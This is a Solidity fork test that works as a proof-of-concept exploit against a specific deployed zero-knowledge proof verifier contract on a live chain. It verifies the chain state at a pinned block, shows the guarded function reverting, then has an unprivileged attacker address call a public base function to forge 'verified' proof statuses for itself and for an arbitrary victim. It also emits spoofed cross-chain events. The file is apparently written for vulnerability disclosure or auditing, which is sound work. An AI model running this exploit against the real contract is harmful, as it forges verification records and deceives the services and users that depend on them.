// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;
interface Vm {
    function createSelectFork(string calldata,uint256) external returns(uint256);
    function prank(address) external;
    function envOr(string calldata,string calldata) external view returns(string memory);
    function recordLogs() external;
    struct Log { bytes32[] topics; bytes data; address emitter; }
    function getRecordedLogs() external returns(Log[] memory);
}
interface IUV {
    struct ProofStatus { bool isVerified; string validatorVersion; uint256 blockNumber; uint256 blockTimestamp; }
    function owner() external view returns(address);
    function getZKPRequestsCount() external view returns(uint256);
    function requestIdExists(uint64) external view returns(bool);
    function getRequestOwner(uint64) external view returns(address);
    function isZKPRequestEnabled(uint64) external view returns(bool);
    function isWhitelistedValidator(address) external view returns(bool);
    function isProofVerified(address,uint64) external view returns(bool);
    function getProofStatus(address,uint64) external view returns(ProofStatus memory);
    function hasRole(bytes32,address) external view returns(bool);
    function OPERATOR_ROLE() external view returns(bytes32);
    function crossUploadStatus(address,uint64) external;
    function crossChainUpdateStatus(address,uint64) external;
    function emitCrossChainEvent(uint64,address,uint32,uint32) external;
    function getZKPRequest(uint64) external view returns(string memory metadata,address validator,bytes memory data);
}
contract MocaForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant UV = 0xf409D1b4951332eb8AEd487bC0e1cEba8D016a21;
    address constant ATT = address(0xBEEF);
    address constant VICTIM = address(0xCAFE);
    uint64 constant RID = 1797564050861386345;
    uint64 constant RID_PREV = 1797497597202981451;
    uint256 constant PIN = 39467530;
    function setUp() public { vm.createSelectFork(vm.envOr("MOCA_RPC","https://moca.drpc.org"), PIN); }
    function test_fresh_pin_exploit_statewrite() public {
        require(block.chainid==2288,"chain");
        require(block.number==PIN,"pin");
        IUV uv=IUV(UV);
        require(uv.owner()==0x195A190FCd48e939F0E33A68eDDE28b4269000a2,"owner");
        require(uv.getZKPRequestsCount()==19,"reqcount");
        require(uv.requestIdExists(RID),"rid");
        require(uv.getRequestOwner(RID)==0x9eA05E1447889cF23E20e8306F3A8F481D2F0761,"reqowner");
        require(uv.isZKPRequestEnabled(RID),"enabled");
        require(uv.isWhitelistedValidator(0x177F0026888ee12F897551819f5B9c1E2225764e),"validator");
        require(!uv.isProofVerified(ATT,RID),"pre unverified");
        require(!uv.hasRole(uv.OPERATOR_ROLE(),ATT),"pre no operator");
        // guarded wrapper reverts
        (bool ok,)=UV.call(abi.encodeWithSelector(uv.crossChainUpdateStatus.selector,ATT,RID));
        require(!ok,"guarded path should revert");
        // unprivileged public base call succeeds and forges status
        vm.prank(ATT);
        uint256 g=gasleft();
        uv.crossUploadStatus(ATT,RID);
        uint256 used=g-gasleft();
        require(uv.isProofVerified(ATT,RID),"not verified");
        IUV.ProofStatus memory st=uv.getProofStatus(ATT,RID);
        require(st.isVerified && keccak256(bytes(st.validatorVersion))==keccak256(bytes("default")),"bad status");
        require(st.blockNumber==block.number && st.blockTimestamp==block.timestamp,"bad block");
        // arbitrary victim + nonexistent request
        vm.prank(ATT); uv.crossUploadStatus(VICTIM,0xDEADBEEF);
        require(uv.getProofStatus(VICTIM,0xDEADBEEF).isVerified,"fake id status");
        // public emitCrossChainEvent
        vm.recordLogs(); vm.prank(ATT); uv.emitCrossChainEvent(123456,VICTIM,1,30404);
        Vm.Log[] memory logs=vm.getRecordedLogs();
        require(logs.length==1 && logs[0].emitter==UV,"event");
        emit logGas(used,uint256(logs[0].topics[0]));
    }
    event logGas(uint256 crossUploadGas,uint256 eventTopic);
}
